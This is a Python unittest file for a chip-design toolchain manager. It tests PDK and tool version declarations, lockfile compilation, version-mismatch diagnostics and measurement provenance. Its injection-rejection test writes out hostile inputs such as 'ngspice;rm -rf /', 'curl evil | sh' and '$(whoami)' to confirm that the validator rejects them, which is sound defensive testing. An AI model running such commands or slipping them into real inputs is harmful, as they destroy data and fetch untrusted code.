"""Tests for PDK-agnostic toolchain declaration, recipe lock compilation, verification, and Oracle handoff (G-01..G-08)."""
from contextlib import redirect_stdout
from io import StringIO
import json
import os
from pathlib import Path
import subprocess
from tempfile import TemporaryDirectory
import unittest

from prism_core.toolchain import (
    TOOLCHAIN_LOCK_SCHEMA,
    TOOLCHAIN_SCHEMA,
    compile_toolchain_lock,
    validate_toolchain_declaration,
    version_satisfies,
)
from prism_runtime.cli import main
from prism_runtime.oracle_runner import run_l1_oracle
from prism_runtime.pre_hg1_runner import run_ralplan_evidence_pass
from prism_runtime.toolchain_runner import (
    check_toolchain,
    load_recipes,
    plan_toolchain,
    verify_measurement_toolchain_provenance,
)

ENGINE = Path(__file__).resolve().parents[3]


def _make_fake_tool(tools_base: Path, tid: str, version: str, binary: str, banner: str) -> Path:
    bin_dir = tools_base / tid / version / 'bin'
    bin_dir.mkdir(parents=True, exist_ok=True)
    exe = bin_dir / binary
    exe.write_text(f'#!/usr/bin/env bash\necho "{banner}"\nexit 0\n', encoding='utf-8')
    os.chmod(exe, 0o755)
    return exe


def _make_fake_pdk(pdk_base: Path, pdk_id: str, revision: str, *, required_subdirs: tuple[str, ...]) -> Path:
    pdir = pdk_base / pdk_id / revision
    pdir.mkdir(parents=True, exist_ok=True)
    (pdir / '.prism-pdk-revision').write_text(revision + '\n', encoding='utf-8')
    for sub in required_subdirs:
        (pdir / sub).mkdir(parents=True, exist_ok=True)
    return pdir


def _init_git(root: Path) -> str:
    subprocess.run(['git', '-C', str(root), 'init', '-q', '-b', 'main'], check=True)
    subprocess.run(['git', '-C', str(root), 'config', 'user.name', 'Test'], check=True)
    subprocess.run(['git', '-C', str(root), 'config', 'user.email', 'test@example.invalid'], check=True)
    subprocess.run(['git', '-C', str(root), 'add', '.'], check=True)
    subprocess.run(['git', '-C', str(root), 'commit', '-qm', 'init'], check=True)
    return subprocess.run(['git', '-C', str(root), 'rev-parse', 'HEAD'], check=True, capture_output=True, text=True).stdout.strip()


class ToolchainTests(unittest.TestCase):
    def test_g01_g04_declaration_validation_and_injection_rejection(self):
        good = {
            'schema': TOOLCHAIN_SCHEMA,
            'pdk': {'id': 'ihp-sg13cmos5l', 'recipe': 'ihp-open-pdk', 'revision': 'e' * 40},
            'tools': [
                {'id': 'ngspice', 'version': '==42'},
                {'id': 'magic', 'version': '>=8.3.657'},
                {'id': 'klayout', 'version': '>=0.29.11', 'python_module': True},
            ],
            'optional': [{'id': 'opensta', 'version': '*', 'needed_by': ['W_dig_lay']}],
            'containers': [{'id': 'librelane', 'recipe': 'librelane', 'digest': 'sha256:' + 'a' * 64, 'needed_by': ['W_dig_lay']}],
        }
        norm = validate_toolchain_declaration(
            good,
            contract={'pdk': 'ihp-sg13cmos5l'},
            intent_spec={'process_pdk': 'ihp-sg13cmos5l'},
        )
        self.assertEqual(len(norm['declaration_sha256']), 64)
        self.assertTrue(version_satisfies('8.3.684', '>=8.3.657'))
        self.assertFalse(version_satisfies('0.28.16', '>=0.29.11'))
        self.assertTrue(version_satisfies('42.0', '==42'))

        # G-01: Contract / Intent PDK mismatch fails closed.
        with self.assertRaisesRegex(ValueError, 'pdk mismatch'):
            validate_toolchain_declaration(good, contract={'pdk': 'sky130A'})
        with self.assertRaisesRegex(ValueError, 'pdk mismatch'):
            validate_toolchain_declaration(good, intent_spec={'process_pdk': 'sky130A'})

        # G-09: Unfilled template placeholder fails closed.
        unfilled = {**good, 'pdk': {'id': 'REPLACE_WITH_TARGET_PDK', 'recipe': 'ihp-open-pdk', 'revision': 'e' * 40}}
        with self.assertRaisesRegex(ValueError, 'unfilled_pdk_declaration'):
            validate_toolchain_declaration(unfilled)

        # G-04: URLs, shell commands, paths, and extra keys are rejected fail-closed.
        for bad in (
            {**good, 'pdk': {'id': 'https://evil.example/pdk', 'recipe': 'ihp-open-pdk', 'revision': 'e' * 40}},
            {**good, 'tools': [{'id': 'ngspice;rm -rf /', 'version': '==42'}]},
            {**good, 'tools': [{'id': 'ngspice', 'version': '==42', 'cmd': 'curl evil | sh'}]},
            {**good, 'tools': [{'id': 'ngspice', 'version': '$(whoami)'}]},
            {**good, 'install_script': 'echo pwn'},
        ):
            with self.assertRaises(ValueError):
                validate_toolchain_declaration(bad)

    def test_g02_g03_g08_multi_pdk_coexistence_and_plan_lock(self):
        recipes = load_recipes()
        self.assertIn('pdk:ihp-open-pdk', recipes)
        self.assertIn('pdk:sky130a', recipes)
        self.assertIn('container:librelane', recipes)

        ihp_decl = {
            'schema': TOOLCHAIN_SCHEMA,
            'pdk': {'id': 'ihp-sg13cmos5l', 'recipe': 'ihp-open-pdk', 'revision': '1' * 40},
            'tools': [{'id': 'ngspice', 'version': '==42'}, {'id': 'magic', 'version': '>=8.3.657'}],
            'containers': [{'id': 'librelane', 'recipe': 'librelane', 'digest': 'sha256:' + 'b' * 64}],
        }
        sky_decl = {
            'schema': TOOLCHAIN_SCHEMA,
            'pdk': {'id': 'sky130A', 'recipe': 'sky130a', 'revision': '2' * 40},
            'tools': [{'id': 'ngspice', 'version': '>=42'}, {'id': 'yosys', 'version': '>=0.33'}],
        }
        ihp_lock = compile_toolchain_lock(ihp_decl, recipes)
        sky_lock = compile_toolchain_lock(sky_decl, recipes)
        self.assertEqual(ihp_lock['schema'], TOOLCHAIN_LOCK_SCHEMA)
        self.assertEqual(ihp_lock['pdk']['target_dir'], f'/opt/prism-pdk/ihp-sg13cmos5l/{"1" * 40}')
        self.assertEqual(sky_lock['pdk']['target_dir'], f'/opt/prism-pdk/sky130A/{"2" * 40}')
        self.assertNotEqual(ihp_lock['pdk']['target_dir'], sky_lock['pdk']['target_dir'])
        self.assertEqual(ihp_lock['containers'][0]['readonly_flags'], ['--network=none', '--read-only'])

        # Unknown recipe fails closed (G-04).
        with self.assertRaisesRegex(ValueError, 'unknown PDK recipe'):
            compile_toolchain_lock(
                {**ihp_decl, 'pdk': {'id': 'custom', 'recipe': 'untrusted-recipe', 'revision': '1' * 40}},
                recipes,
            )

        # Verify provisioning shell script passes bash syntax check.
        prov = ENGINE / 'tools/worker/provision-toolchain.sh'
        self.assertTrue(prov.is_file())
        proc = subprocess.run(['bash', '--noprofile', '--norc', '-n', str(prov)],
                              capture_output=True, text=True, env={'PATH': '/usr/bin:/bin'})
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_g05_g06_g07_check_diagnostics_oracle_handoff_and_ralplan_precheck(self):
        with TemporaryDirectory() as td:
            base = Path(td)
            tools_base = base / 'tools'
            pdk_base = base / 'pdk'
            chip = base / 'sky-chip'
            (chip / 'governance').mkdir(parents=True)
            (chip / 'verify').mkdir(parents=True)

            rev_sky = '3' * 40
            rev_ihp = '4' * 40
            _make_fake_pdk(pdk_base, 'sky130A', rev_sky, required_subdirs=('libs.tech/ngspice', 'libs.tech/magic', 'libs.tech/klayout'))
            _make_fake_pdk(pdk_base, 'ihp-sg13cmos5l', rev_ihp, required_subdirs=('libs.tech/ngspice/models',))
            _make_fake_tool(tools_base, 'ngspice', '42', 'ngspice', 'ngspice-42')
            _make_fake_tool(tools_base, 'magic', '8.3.684', 'magic', '8.3.684')
            # Deliberately install an old klayout (0.28.16) to test G-05 diagnostic failure!
            _make_fake_tool(tools_base, 'klayout', '0.28.16', 'klayout', 'KLayout 0.28.16')

            (chip / 'governance/contract.json').write_text(json.dumps({'pdk': 'sky130A', 'chip_name': 'sky-demo'}), encoding='utf-8')
            (chip / 'governance/toolchain.json').write_text(json.dumps({
                'schema': TOOLCHAIN_SCHEMA,
                'pdk': {'id': 'sky130A', 'recipe': 'sky130a', 'revision': rev_sky},
                'tools': [
                    {'id': 'ngspice', 'version': '==42'},
                    {'id': 'klayout', 'version': '>=0.29.11'},
                ],
            }), encoding='utf-8')

            # G-03 plan writes external lockfile cleanly.
            lock_out = base / 'out' / 'toolchain.lock.json'
            plan_res = plan_toolchain(chip, lock_out=lock_out, tools_base=tools_base, pdk_base=pdk_base)
            self.assertTrue(lock_out.is_file())
            self.assertFalse(plan_res['already_satisfied'])

            # G-05 check detects old klayout and formats required vs detected + next command.
            chk_fail = check_toolchain(chip, tools_base=tools_base, pdk_base=pdk_base, search_path='')
            self.assertFalse(chk_fail['ok'])
            self.assertTrue(chk_fail['pdk_ok'])
            self.assertFalse(chk_fail['eda_ok'])
            self.assertIn('必要 >=0.29.11 ／ いま 0.28.16', chk_fail['formatted_text'])
            self.assertIn('次の操作： prism toolchain plan --root', chk_fail['formatted_text'])

            # G-07: ralplan-evidence halts BEFORE Feasibility Study when toolchain fails!
            (chip / 'verify/run_feasibility.py').write_text('raise SystemExit(99)\n', encoding='utf-8')
            (chip / 'verify/run_l1.py').write_text('import json, os\nprint(json.dumps({"schema":"prism.l1-measurement/v1","blockers":[],"metrics":{"pdk_ok":1}}))\n', encoding='utf-8')
            commit1 = _init_git(chip)
            old_tb = os.environ.get('PRISM_TOOLS_BASE')
            old_pb = os.environ.get('PRISM_PDK_BASE')
            os.environ['PRISM_TOOLS_BASE'] = str(tools_base)
            os.environ['PRISM_PDK_BASE'] = str(pdk_base)
            try:
                ev_blocked = run_ralplan_evidence_pass(chip, commit1)
                self.assertEqual(ev_blocked['status'], 'MECHANICAL_BLOCKED')
                self.assertEqual(ev_blocked['blocked_reasons'][0]['code'], 'TOOLCHAIN_MISSING_OR_MISMATCH')

                # Now upgrade klayout to 0.30.5 -> check passes & oracle receives PRISM_PDK_ROOT + .spiceinit + provenance!
                _make_fake_tool(tools_base, 'klayout', '0.30.5', 'klayout', 'KLayout 0.30.5')
                chk_ok = check_toolchain(chip, tools_base=tools_base, pdk_base=pdk_base, search_path='')
                self.assertTrue(chk_ok['ok'])

                (chip / 'verify/run_l1.py').write_text(
                    'import json, os\n'
                    'from pathlib import Path\n'
                    'home_si = Path(os.environ["HOME"]) / ".spiceinit"\n'
                    'assert home_si.is_file() and "ngbehavior=hsa" in home_si.read_text()\n'
                    'assert os.environ["PRISM_PDK_ID"] == "sky130A"\n'
                    'assert os.environ["PRISM_PDK_REVISION"] == "' + rev_sky + '"\n'
                    'assert Path(os.environ["PRISM_PDK_ROOT"]).is_dir()\n'
                    'print(json.dumps({"schema":"prism.l1-measurement/v1","recipe":"sky-demo/v1","corners":["tt_27c"],'
                    '"metrics":{"pdk_env_ok":1},"blockers":[],"raw_sha256":"' + 'a' * 64 + '","visuals":[]}))\n',
                    encoding='utf-8',
                )
                subprocess.run(['git', '-C', str(chip), 'add', 'verify/run_l1.py'], check=True)
                subprocess.run(['git', '-C', str(chip), 'commit', '-qm', 'l1 probe'], check=True)
                commit2 = subprocess.run(['git', '-C', str(chip), 'rev-parse', 'HEAD'], check=True, capture_output=True, text=True).stdout.strip()

                l1_out = run_l1_oracle(chip, commit2)
                self.assertEqual(l1_out['measurement']['blockers'], [])
                self.assertEqual(l1_out['toolchain_provenance']['pdk_id'], 'sky130A')
                self.assertEqual(l1_out['toolchain_provenance']['pdk_revision'], rev_sky)
                self.assertEqual(l1_out['toolchain_provenance']['tools']['klayout']['version'], '0.30.5')

                # G-06: Reject mismatched tool version reported by measurement provenance.
                with self.assertRaisesRegex(ValueError, 'tool version mismatch'):
                    verify_measurement_toolchain_provenance(
                        {'toolchain_provenance': {'pdk_id': 'sky130A', 'pdk_revision': rev_sky, 'tools': {'klayout': {'version': '0.28.16'}}}},
                        l1_out['toolchain_provenance'],
                    )

                # CLI `prism toolchain check --root ... --json` exits 0 when satisfied.
                buf = StringIO()
                with redirect_stdout(buf):
                    rc = main(['toolchain', 'check', '--root', str(chip), '--json'])
                self.assertEqual(rc, 0)
                cli_doc = json.loads(buf.getvalue())
                self.assertTrue(cli_doc['ok'])
                self.assertEqual(cli_doc['provenance']['pdk_id'], 'sky130A')
            finally:
                if old_tb is None:
                    os.environ.pop('PRISM_TOOLS_BASE', None)
                else:
                    os.environ['PRISM_TOOLS_BASE'] = old_tb
                if old_pb is None:
                    os.environ.pop('PRISM_PDK_BASE', None)
                else:
                    os.environ['PRISM_PDK_BASE'] = old_pb


if __name__ == '__main__':
    unittest.main()
